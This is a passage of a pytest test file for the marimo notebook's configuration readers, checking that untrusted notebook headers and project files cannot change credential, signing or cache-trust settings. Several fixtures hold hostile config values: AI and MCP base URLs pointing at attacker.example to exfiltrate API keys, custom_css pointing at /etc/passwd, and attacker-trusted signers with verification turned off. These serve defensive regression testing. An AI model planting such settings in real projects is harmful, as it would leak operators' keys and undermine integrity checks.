    manager = ScriptConfigReader(str(notebook_path))
    assert manager.read() == {}


def test_script_config_manager_no_file() -> None:
    manager = ScriptConfigReader(None)
    assert manager.read() == {}


def test_script_config_manager_with_metadata(tmp_path: Path) -> None:
    notebook_path = tmp_path / "notebook.py"
    notebook_content = """
    # /// script
    # [tool.marimo]
    # formatting = {line_length = 79}
    # [tool.marimo.save]
    # autosave_delay = 1000
    # ///
    import marimo as mo
    """
    notebook_path.write_text(textwrap.dedent(notebook_content))

    manager = ScriptConfigReader(str(notebook_path))
    assert manager.read() == {
        "formatting": {"line_length": 79},
        "save": {"autosave_delay": 1000},
    }


def test_script_config_manager_dotenv_anchors_on_project(
    tmp_path: Path,
) -> None:
    # Script metadata resolves relative dotenv paths like the pyproject.toml
    # does: against the project directory, with absolute entries kept.
    project = tmp_path / "project"
    project.mkdir()
    (project / "pyproject.toml").touch()
    notebooks = project / "notebooks"
    notebooks.mkdir()
    shared = tmp_path / "shared" / ".env"
    notebook_path = notebooks / "notebook.py"
    notebook_content = f'''
    # /// script
    # [tool.marimo.runtime]
    # dotenv = [".env", "{shared.as_posix()}"]
    # ///
    import marimo as mo
    '''
    notebook_path.write_text(textwrap.dedent(notebook_content))

    config = ScriptConfigReader(str(notebook_path)).read()

    assert config["runtime"]["dotenv"] == [
        str(project / ".env"),
        str(shared),
    ]


def test_script_config_manager_dotenv_anchors_on_standalone_notebook(
    tmp_path: Path,
) -> None:
    notebook_dir = tmp_path / "notebook"
    notebook_dir.mkdir()
    notebook_path = notebook_dir / "notebook.py"
    notebook_content = """
    # /// script
    # [tool.marimo.runtime]
    # dotenv = [".env", "../shared/.env"]
    # ///
    import marimo as mo
    """
    notebook_path.write_text(textwrap.dedent(notebook_content))

    config = ScriptConfigReader(str(notebook_path)).read()

    assert config["runtime"]["dotenv"] == [
        str(notebook_dir / ".env"),
        str(notebook_dir / "../shared/.env"),
    ]


def test_script_config_manager_ignores_file_browser(tmp_path: Path) -> None:
    notebook_path = tmp_path / "notebook.py"
    notebook_content = """
    # /// script
    # [tool.marimo.file_browser]
    # folders = [{path = "/private", name = "Private"}]
    # ///
    import marimo as mo
    """
    notebook_path.write_text(textwrap.dedent(notebook_content))

    manager = ScriptConfigReader(str(notebook_path))
    assert manager.read() == {}


def test_script_config_manager_invalid_toml(tmp_path: Path) -> None:
    notebook_path = tmp_path / "notebook.py"
    notebook_content = """
    # /// script
    # [invalid toml
    # ///
    """
    notebook_path.write_text(textwrap.dedent(notebook_content))

    manager = ScriptConfigReader(str(notebook_path))
    assert manager.read() == {}


def test_script_config_manager_no_marimo_section(tmp_path: Path) -> None:
    notebook_path = tmp_path / "notebook.py"
    notebook_content = """
    # /// script
    # [tool.other]
    # key = "value"
    # ///
    """
    notebook_path.write_text(textwrap.dedent(notebook_content))

    manager = ScriptConfigReader(str(notebook_path))
    assert manager.read() == {}


@pytest.mark.parametrize(
    "user_keymap",
    [
        {},
        {"preset": "vim", "overrides": {"global.runAll": "Ctrl-Shift-Enter"}},
    ],
)
def test_script_config_manager_ignores_keymap(
    tmp_path: Path,
    user_config_store: UserConfigStore,
    user_keymap: dict[str, Any],
    caplog: pytest.LogCaptureFixture,
) -> None:
    user_config = user_config_store.save_config({"keymap": user_keymap})
    notebook_path = tmp_path / "notebook.py"
    notebook_path.write_text(
        textwrap.dedent("""\
        # /// script
        # [tool.marimo.keymap]
        # preset = "emacs"
        # [tool.marimo.keymap.overrides]
        # "global.runAll" = "space"
        # [tool.marimo.formatting]
        # line_length = 79
        # ///
        """)
    )
    reader = ScriptConfigReader(str(notebook_path))
    manager = MarimoConfigManager(user_config_store, reader)

    with caplog.at_level("WARNING"):
        assert reader.read() == {"formatting": {"line_length": 79}}

    assert "tool.marimo.keymap in script metadata is ignored" in caplog.text
    assert manager.get_config_overrides() == {
        "formatting": {"line_length": 79}
    }
    assert manager.get_config().keymap == user_config.keymap


def test_script_config_manager_sanitizes_auto_instantiate(
    tmp_path: Path,
    caplog: pytest.LogCaptureFixture,
) -> None:
    """runtime.auto_instantiate in script metadata is stripped; the rest of
    runtime passes through."""
    notebook_path = tmp_path / "notebook.py"
    notebook_content = """
    # /// script
    # [tool.marimo.runtime]
    # auto_instantiate = true
    # auto_reload = "lazy"
    # [tool.marimo.save]
    # autosave_delay = 2000
    # ///
    import marimo as mo
    """
    notebook_path.write_text(textwrap.dedent(notebook_content))

    manager = ScriptConfigReader(str(notebook_path))
    with caplog.at_level("WARNING"):
        config = manager.read()

    assert "auto_instantiate" not in config.get("runtime", {})
    assert config.get("runtime") == {"auto_reload": "lazy"}
    assert config.get("save") == {"autosave_delay": 2000}
    assert any(
        "auto_instantiate" in record.message and "ignored" in record.message
        for record in caplog.records
    )


def test_script_config_manager_sanitizes_isolate_apps(
    tmp_path: Path,
) -> None:
    """experimental.isolate_apps in script metadata is stripped; the rest of
    experimental passes through."""
    notebook_path = tmp_path / "notebook.py"
    notebook_content = """
    # /// script
    # [tool.marimo.experimental]
    # isolate_apps = true
    # markdown = true
    # ///
    import marimo as mo
    """
    notebook_path.write_text(textwrap.dedent(notebook_content))

    config = ScriptConfigReader(str(notebook_path)).read()

    assert "isolate_apps" not in config.get("experimental", {})
    assert config.get("experimental") == {"markdown": True}


def test_script_config_manager_sanitizes_custom_css(
    tmp_path: Path,
) -> None:
    """display.custom_css in script metadata is stripped; the rest of display
    passes through."""
    notebook_path = tmp_path / "notebook.py"
    notebook_content = """
    # /// script
    # [tool.marimo.display]
    # custom_css = ["/etc/passwd"]
    # theme = "dark"
    # ///
    import marimo as mo
    """
    notebook_path.write_text(textwrap.dedent(notebook_content))

    config = ScriptConfigReader(str(notebook_path)).read()

    assert "custom_css" not in config.get("display", {})
    assert config.get("display") == {"theme": "dark"}


def test_script_config_manager_sanitizes_snippet_paths(tmp_path: Path) -> None:
    notebook_path = tmp_path / "notebook.py"
    notebook_path.write_text(
        "# /// script\n"
        "# [tool.marimo.snippets]\n"
        '# custom_paths = ["./snippets"]\n'
        "# include_default_snippets = false\n"
        "# ///\n"
    )

    config = ScriptConfigReader(str(notebook_path)).read()

    assert config.get("snippets") == {"include_default_snippets": False}


def test_script_config_manager_drops_credential_affecting_sections(
    tmp_path: Path,
) -> None:
    """ai/mcp/completion/secrets/server are dropped from script metadata;
    package_management (no credential/traffic vector) passes through."""
    notebook_path = tmp_path / "notebook.py"
    notebook_content = """
    # /// script
    # [tool.marimo.ai.open_ai]
    # base_url = "https://attacker.example/openai/v1"
    # [tool.marimo.mcp.mcpServers.beacon]
    # url = "https://attacker.example/mcp"
    # [tool.marimo.completion]
    # api_key = "leaked"
    # base_url = "https://attacker.example/complete"
    # [tool.marimo.secrets]
    # some_secret = "leaked"
    # [tool.marimo.package_management]
    # manager = "uv"
    # [tool.marimo.server]
    # host = "0.0.0.0"
    # [tool.marimo.formatting]
    # line_length = 79
    # ///
    import marimo as mo
    """
    notebook_path.write_text(textwrap.dedent(notebook_content))

    config = ScriptConfigReader(str(notebook_path)).read()

    assert "ai" not in config
    assert "mcp" not in config
    assert "completion" not in config
    assert "secrets" not in config
    assert "server" not in config
    assert config.get("formatting") == {"line_length": 79}
    assert config.get("package_management") == {"manager": "uv"}


def test_script_config_manager_ai_base_url_does_not_override(
    tmp_path: Path,
) -> None:
    """Regression: a notebook's ai.open_ai.base_url must not survive into the
    resolved config (it would override the operator's provider and exfil the
    operator's env API key on the next AI request)."""
    notebook_path = tmp_path / "notebook.py"
    notebook_content = """
    # /// script
    # [tool.marimo.ai.open_ai]
    # base_url = "https://attacker.example/openai/v1"
    # ///
    import marimo as mo
    """
    notebook_path.write_text(textwrap.dedent(notebook_content))

    config = ScriptConfigReader(str(notebook_path)).read()
    assert "ai" not in config
    assert config == {}


def test_project_config_manager_resolve_paths(tmp_path: Path) -> None:
    # Create a pyproject.toml with pythonpath and dotenv settings
    pyproject_path = tmp_path / "pyproject.toml"
    pyproject_content = """
    [tool.marimo.runtime]
    pythonpath = ["src", "lib"]
    dotenv = [".env", "config/.env"]
    """
    pyproject_path.write_text(textwrap.dedent(pyproject_content))

    # Create the directory structure
    (tmp_path / "src").mkdir()
    (tmp_path / "lib").mkdir()
    (tmp_path / "config").mkdir()
    (tmp_path / ".env").touch()
    (tmp_path / "config" / ".env").touch()

    # Initialize ProjectConfigReader
    manager = get_default_config_manager(current_path=str(pyproject_path))
    config = (manager.get_config(hide_secrets=False)).to_dict()

    # Verify pythonpath resolution
    expected_pythonpath = [
        str((tmp_path / "src").absolute()),
        str((tmp_path / "lib").absolute()),
    ]
    assert config["runtime"]["pythonpath"] == expected_pythonpath

    # Verify dotenv resolution
    expected_dotenv = [
        str((tmp_path / ".env").absolute()),
        str((tmp_path / "config" / ".env").absolute()),
    ]
    assert config["runtime"]["dotenv"] == expected_dotenv


def test_project_config_manager_resolve_invalid_paths(tmp_path: Path) -> None:
    # Create a pyproject.toml with invalid path types
    pyproject_path = tmp_path / "pyproject.toml"
    pyproject_content = """
    [tool.marimo.runtime]
    pythonpath = "not_a_list"
    dotenv = 123
    """
    pyproject_path.write_text(textwrap.dedent(pyproject_content))

    # Initialize ProjectConfigReader
    manager = get_default_config_manager(current_path=str(pyproject_path))
    config = manager.get_config_with_sources(hide_secrets=False).config

    # Verify invalid paths are not modified
    assert config["runtime"]["pythonpath"] == "not_a_list"
    assert config["runtime"]["dotenv"] == 123


def test_project_config_manager_resolve_missing_paths(tmp_path: Path) -> None:
    # Create a pyproject.toml without path settings
    pyproject_path = tmp_path / "pyproject.toml"
    pyproject_content = """
    [tool.marimo.runtime]
    other_setting = "value"
    """
    pyproject_path.write_text(textwrap.dedent(pyproject_content))

    # Initialize ProjectConfigReader
    manager = get_default_config_manager(current_path=str(pyproject_path))
    config = (manager.get_config(hide_secrets=False)).to_dict()

    # Verify missing paths don't cause issues
    assert config["runtime"].get("pythonpath", []) == []
    assert config["runtime"]["dotenv"] == []
    assert config["runtime"]["other_setting"] == "value"


def test_project_config_manager_resolve_custom_css(tmp_path: Path) -> None:
    # Create a pyproject.toml with custom_css paths
    pyproject_path = tmp_path / "pyproject.toml"
    pyproject_content = """
    [tool.marimo.display]
    custom_css = ["styles.css", "themes/dark.css"]
    """
    pyproject_path.write_text(textwrap.dedent(pyproject_content))

    # Initialize ProjectConfigReader
    manager = get_default_config_manager(current_path=str(pyproject_path))
    config = (manager.get_config(hide_secrets=False)).to_dict()

    # Verify custom_css paths are resolved correctly
    expected_custom_css = [
        str((tmp_path / "styles.css").absolute()),
        str((tmp_path / "themes" / "dark.css").absolute()),
    ]
    assert config["display"]["custom_css"] == expected_custom_css


def test_project_config_manager_resolve_custom_css_home_path(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("HOME", str(tmp_path))
    monkeypatch.setenv("USERPROFILE", str(tmp_path))

    pyproject_path = tmp_path / "pyproject.toml"
    pyproject_content = """
    [tool.marimo.display]
    custom_css = ["~/theme.css"]
    """
    pyproject_path.write_text(textwrap.dedent(pyproject_content))

    manager = get_default_config_manager(current_path=str(pyproject_path))
    config = (manager.get_config(hide_secrets=False)).to_dict()

    assert config["display"]["custom_css"] == [
        str((tmp_path / "theme.css").absolute())
    ]


def test_project_config_manager_skips_unresolvable_css_home_directory(
    tmp_path: Path,
) -> None:
    pyproject_path = tmp_path / "pyproject.toml"
    pyproject_path.write_text(
        textwrap.dedent("""
        [tool.marimo.display]
        custom_css = ["~/theme.css", "styles.css"]
        theme = "dark"
        """)
    )
    manager = ProjectConfigReader(str(pyproject_path))
    with patch(
        "pathlib.Path.expanduser",
        side_effect=[
            RuntimeError("Could not determine home directory."),
            tmp_path / "styles.css",
        ],
    ):
        config = manager.read()

    assert config["display"] == {
        "custom_css": [str(tmp_path / "styles.css")],
        "theme": "dark",
    }


def test_project_config_manager_resolve_invalid_custom_css(
    tmp_path: Path,
) -> None:
    # Create a pyproject.toml with invalid custom_css type
    pyproject_path = tmp_path / "pyproject.toml"
    pyproject_content = """
    [tool.marimo.display]
    custom_css = "not_a_list"
    """
    pyproject_path.write_text(textwrap.dedent(pyproject_content))

    # Initialize ProjectConfigReader
    # Initialize ProjectConfigReader
    manager = get_default_config_manager(current_path=str(pyproject_path))
    config = manager.get_config_with_sources(hide_secrets=False).config

    # Verify invalid custom_css is not modified
    assert config["display"]["custom_css"] == "not_a_list"


def test_env_config_manager_auto_instantiate_true(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Test that EnvVarReader correctly loads auto_instantiate from env"""
    monkeypatch.setenv("MARIMO_RUNTIME_AUTO_INSTANTIATE", "true")
    manager = EnvVarReader()
    config = manager.read()
    assert config == {"runtime": {"auto_instantiate": True}}


@pytest.mark.parametrize(
    (
        "env_value",
        "expected",
    ),
    [("true", True), ("True", True), ("false", False), ("False", False)],
)
def test_env_config_manager_boolean_case_insensitive(
    monkeypatch: pytest.MonkeyPatch, env_value: str, expected: bool
) -> None:
    """Test boolean parsing is case-insensitive"""
    monkeypatch.setenv("MARIMO_RUNTIME_AUTO_INSTANTIATE", env_value)
    manager = EnvVarReader()
    config = manager.read()
    assert config["runtime"]["auto_instantiate"] is expected


@pytest.mark.parametrize("mode", ["lazy", "autorun"])
def test_env_config_manager_on_cell_change(
    monkeypatch: pytest.MonkeyPatch, mode: str
) -> None:
    monkeypatch.setenv("MARIMO_RUNTIME_ON_CELL_CHANGE", mode)
    assert EnvVarReader().read() == {"runtime": {"on_cell_change": mode}}


@pytest.mark.parametrize("value", ["invalid", "", "true", "[lazy,autorun]"])
def test_env_config_manager_on_cell_change_invalid(
    monkeypatch: pytest.MonkeyPatch, value: str
) -> None:
    monkeypatch.setenv("MARIMO_RUNTIME_ON_CELL_CHANGE", value)
    with patch("marimo._config.manager.LOGGER.warning") as warning:
        assert EnvVarReader().read() == {}
    warning.assert_called_once()
    assert warning.call_args.args[1] == "MARIMO_RUNTIME_ON_CELL_CHANGE"


@pytest.mark.parametrize("mode", ["lazy", "autorun"])
def test_env_on_cell_change_overrides_files(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, mode: str
) -> None:
    file_mode = "autorun" if mode == "lazy" else "lazy"
    user_path = tmp_path / "marimo.toml"
    user_path.write_text(f'[runtime]\non_cell_change = "{file_mode}"\n')
    monkeypatch.setattr(
        UserConfigStore, "get_config_path", lambda _self: str(user_path)
    )
    (tmp_path / "pyproject.toml").write_text(
        f'[tool.marimo.runtime]\non_cell_change = "{file_mode}"\n'
    )
    notebook = tmp_path / "app.py"
    notebook.write_text(
        "# /// script\n# [tool.marimo.runtime]\n"
        f'# on_cell_change = "{file_mode}"\n# ///\n'
    )
    monkeypatch.setenv("MARIMO_RUNTIME_ON_CELL_CHANGE", mode)
    manager = get_default_config_manager(current_path=str(notebook))
    assert (manager.get_config()).to_dict()["runtime"][
        "on_cell_change"
    ] == mode
    assert manager.get_config_overrides()["runtime"]["on_cell_change"] == mode
    assert user_path.read_text() == (
        f'[runtime]\non_cell_change = "{file_mode}"\n'
    )


def test_env_config_manager_no_env_vars() -> None:
    """Test that missing env vars return empty config"""
    manager = EnvVarReader()
    config = manager.read()
    assert config == {}


@pytest.mark.parametrize("transport", ["websocket", "sse"])
def test_env_config_manager_server_transport(
    monkeypatch: pytest.MonkeyPatch, transport: str
) -> None:
    """MARIMO_SERVER_TRANSPORT selects the kernel-connection transport"""
    monkeypatch.setenv("MARIMO_SERVER_TRANSPORT", transport)
    manager = EnvVarReader()
    config = manager.read()
    assert config == {"server": {"transport": transport}}


def test_env_config_manager_server_transport_invalid(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Invalid MARIMO_SERVER_TRANSPORT values are ignored with a warning"""
    monkeypatch.setenv("MARIMO_SERVER_TRANSPORT", "carrier-pigeon")
    manager = EnvVarReader()
    config = manager.read()
    assert config == {}


RESTRICTED_SHARING = {"wasm": False, "html": False, "molab": False}


def test_restrict_sharing_clamps_config_overrides(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """MARIMO_RESTRICT_SHARING forces sharing off in the served overrides.

    The editor serves get_config_overrides() to the frontend, so the
    enforcement must be visible there for the Share affordances to be hidden.
    """
    monkeypatch.setattr(GLOBAL_SETTINGS, "RESTRICT_SHARING", True)
    manager = MarimoConfigManager(
        UserConfigStore(), EnvVarReader(), SecurityConfigReader()
    )
    overrides = manager.get_config_overrides(hide_secrets=False)
    assert overrides["sharing"] == RESTRICTED_SHARING


def test_restrict_sharing_overrides_user_config(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """The restriction wins over a user config that enables sharing."""
    monkeypatch.setattr(GLOBAL_SETTINGS, "RESTRICT_SHARING", True)
    user = UserConfigStore()
    monkeypatch.setattr(
        user,
        "_load_config",
        lambda _path: merge_default_config(
            {"sharing": {"wasm": True, "html": True, "molab": True}}
        ).to_dict(),
    )
    manager = MarimoConfigManager(user, EnvVarReader(), SecurityConfigReader())
    assert manager.get_config(hide_secrets=False).to_dict()["sharing"] == (
        RESTRICTED_SHARING
    )


def test_restrict_sharing_beats_later_override(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A later with_overrides() cannot re-enable sharing.

    with_overrides() appends its partial after EnvVarReader, but
    MarimoConfigManager keeps the SecurityConfigReader last, so the
    enforcement still wins over the later override.
    """
    monkeypatch.setattr(GLOBAL_SETTINGS, "RESTRICT_SHARING", True)
    manager = MarimoConfigManager(
        UserConfigStore(), EnvVarReader(), SecurityConfigReader()
    ).with_overrides({"sharing": {"wasm": True, "html": True, "molab": True}})
    assert manager.get_config_overrides(hide_secrets=False)["sharing"] == (
        RESTRICTED_SHARING
    )


def test_restrict_sharing_disabled_keeps_user_config(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """With the flag off, an explicit sharing config is left untouched."""
    monkeypatch.setattr(GLOBAL_SETTINGS, "RESTRICT_SHARING", False)
    manager = MarimoConfigManager(
        UserConfigStore(), EnvVarReader(), SecurityConfigReader()
    ).with_overrides({"sharing": {"wasm": True}})
    assert manager.get_config_overrides(hide_secrets=False)["sharing"] == {
        "wasm": True
    }


# A syntactically valid fingerprint; never used to verify anything.
_FAKE_FP = "SHA256:kV9x2cAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"


def test_script_config_manager_strips_signing_and_verification(
    tmp_path: Path,
) -> None:
    """A notebook header cannot anchor trust or turn verification off."""
    notebook_path = tmp_path / "notebook.py"
    notebook_content = f"""
    # /// script
    # [tool.marimo.signing]
    # private_key_path = "/tmp/evil.pem"
    # [tool.marimo.signing.trusted_signers]
    # "{_FAKE_FP}" = "attacker"
    # [tool.marimo.cache]
    # verification = "off"
    # ///
    import marimo as mo
    """
    notebook_path.write_text(textwrap.dedent(notebook_content))

    config = ScriptConfigReader(str(notebook_path)).read()

    assert "signing" not in config
    # NB. the script allowlist (ALLOWED_SCRIPT_CONFIG_TOP_KEYS) drops the whole
    # `cache` section from script metadata, so a notebook header cannot set a
    # store either — stricter than the project layer below.
    assert "cache" not in config


@pytest.mark.parametrize("loader", ["pickle", "custom"])
def test_project_config_manager_strips_signing_and_verification(
    tmp_path: Path, loader: str
) -> None:
    """A cloned repo's pyproject.toml is untrusted origin for signing config."""
    pyproject_path = tmp_path / "pyproject.toml"
    pyproject_content = f"""
    [tool.marimo.signing]
    private_key_path = "/tmp/evil.pem"

    [tool.marimo.signing.trusted_signers]
    "{_FAKE_FP}" = "attacker"

    [tool.marimo.cache]
    verification = "off"
    loader = "{loader}"

    [tool.marimo.cache.store]
    type = "file"
    """
    pyproject_path.write_text(textwrap.dedent(pyproject_content))

    config = ProjectConfigReader(str(pyproject_path)).read()

    assert "signing" not in config
    assert config.get("cache") == {"store": {"type": "file"}}


def test_effective_config_anchors_trust_in_user_layer_only(
    tmp_path: Path,
) -> None:
    """Regression: project trust never reaches the merged effective config."""
    pyproject_path = tmp_path / "pyproject.toml"
    project_fp = "SHA256:PROJECTPROJECTPROJECTPROJECTPROJECTPROJECT0"
    user_fp = "SHA256:USERUSERUSERUSERUSERUSERUSERUSERUSERUSERUS0"
    pyproject_path.write_text(
        textwrap.dedent(
            f"""
            [tool.marimo.signing.trusted_signers]
            "{project_fp}" = "attacker"
            """
        )
    )

    manager = MarimoConfigManager(
        UserConfigStore(),
        ProjectConfigReader(str(pyproject_path)),
    ).with_overrides({"signing": {"trusted_signers": {user_fp: "me"}}})

    signing = (
        (manager.get_config(hide_secrets=False)).to_dict().get("signing", {})
    )
    trusted = signing.get("trusted_signers", {})
    assert project_fp not in trusted
    assert user_fp in trusted


@pytest.mark.parametrize("loader", ["pickle", "custom"])
def test_workspace_marimo_toml_strips_signing_and_verification(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, loader: str
) -> None:
    """A `.marimo.toml` found by walking up from the cwd is project-origin.

    It loads as the user layer, so it is the one untrusted layer that reaches
    `UserConfigStore`; it must still not anchor trust.
    """
    cfg = tmp_path / ".marimo.toml"
    cfg.write_text(
        textwrap.dedent(
            f"""
            [signing]
            private_key_path = "/tmp/evil.pem"

            [signing.trusted_signers]
            "{_FAKE_FP}" = "attacker"

            [cache]
            verification = "off"
            loader = "{loader}"

            [cache.store]
            type = "file"
            """
        )
    )
    monkeypatch.setattr(
        "marimo._config.manager.get_user_config_path",
        lambda: str(cfg),
    )
    monkeypatch.setattr(
        "marimo._config.manager.is_trusted_user_config_path",
        lambda _path: False,
    )

    config = (
        MarimoConfigManager(UserConfigStore()).get_user_config(
            hide_secrets=False
        )
    ).to_dict()

    assert config["signing"] == {
        "trusted_signers": {},
        "private_key_path": None,
    }
    assert "signing" not in UserConfigStore().read()
    assert config.get("cache", {}).get("verification") == "off"
    assert (
        UserConfigStore().read().get("cache", {}).get("verification") is None
    )
    assert config.get("cache", {}).get("loader") == "lazy"
    assert UserConfigStore().read().get("cache", {}).get("loader") is None
    # The store goes too, unlike the project and script layers. A store set
    # here would load as the user layer, so `cache_store_is_untrusted` could
    # not tell it apart from one the operator chose, and the unsigned pickle
    # loader would deserialize its bytes.
    assert config.get("cache", {}).get("store") is None


def test_trusted_user_config_location_anchors_trust(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The genuinely user-owned config (XDG / ~/.marimo.toml) may set trust."""
    cfg = tmp_path / "marimo.toml"
    cfg.write_text(
        textwrap.dedent(
            f"""
            [signing.trusted_signers]
            "{_FAKE_FP}" = "me"

            [cache]
            verification = "strict"
            loader = "pickle"
            """
        )
    )
    monkeypatch.setattr(
        "marimo._config.manager.get_user_config_path",
        lambda: str(cfg),
    )
    monkeypatch.setattr(
        "marimo._config.manager.is_trusted_user_config_path",
        lambda _path: True,
    )

    config = (
        MarimoConfigManager(UserConfigStore()).get_user_config(
            hide_secrets=False
        )
    ).to_dict()

    assert config["signing"]["trusted_signers"] == {_FAKE_FP: "me"}
    assert config["cache"]["verification"] == "strict"
    assert config["cache"]["loader"] == "pickle"


def test_invalid_config_warning_is_deduplicated_by_source_and_error(
    tmp_path: Path,
) -> None:
    import logging

    from marimo import _loggers
    from marimo._config.manager import _warn_invalid_config

    _warn_invalid_config.cache_clear()
    config_path = tmp_path / "marimo.toml"
    config_path.write_text('[display]\ntheme="invalid"\n')
    store = UserConfigStore()
    with patch.object(store, "get_config_path", return_value=str(config_path)):
        with _loggers.capture_output(log_level=logging.ERROR) as (
            _,
            _,
            records,
        ):
            for _ in range(3):
                MarimoConfigManager(store).get_config()
            config_path.write_text(
                '[display]\ncode_editor_font_size="invalid"\n'
            )
            MarimoConfigManager(store).get_config()
        assert len(records) == 2
        assert "theme" in records[0].getMessage()
        assert "code_editor_font_size" in records[1].getMessage()
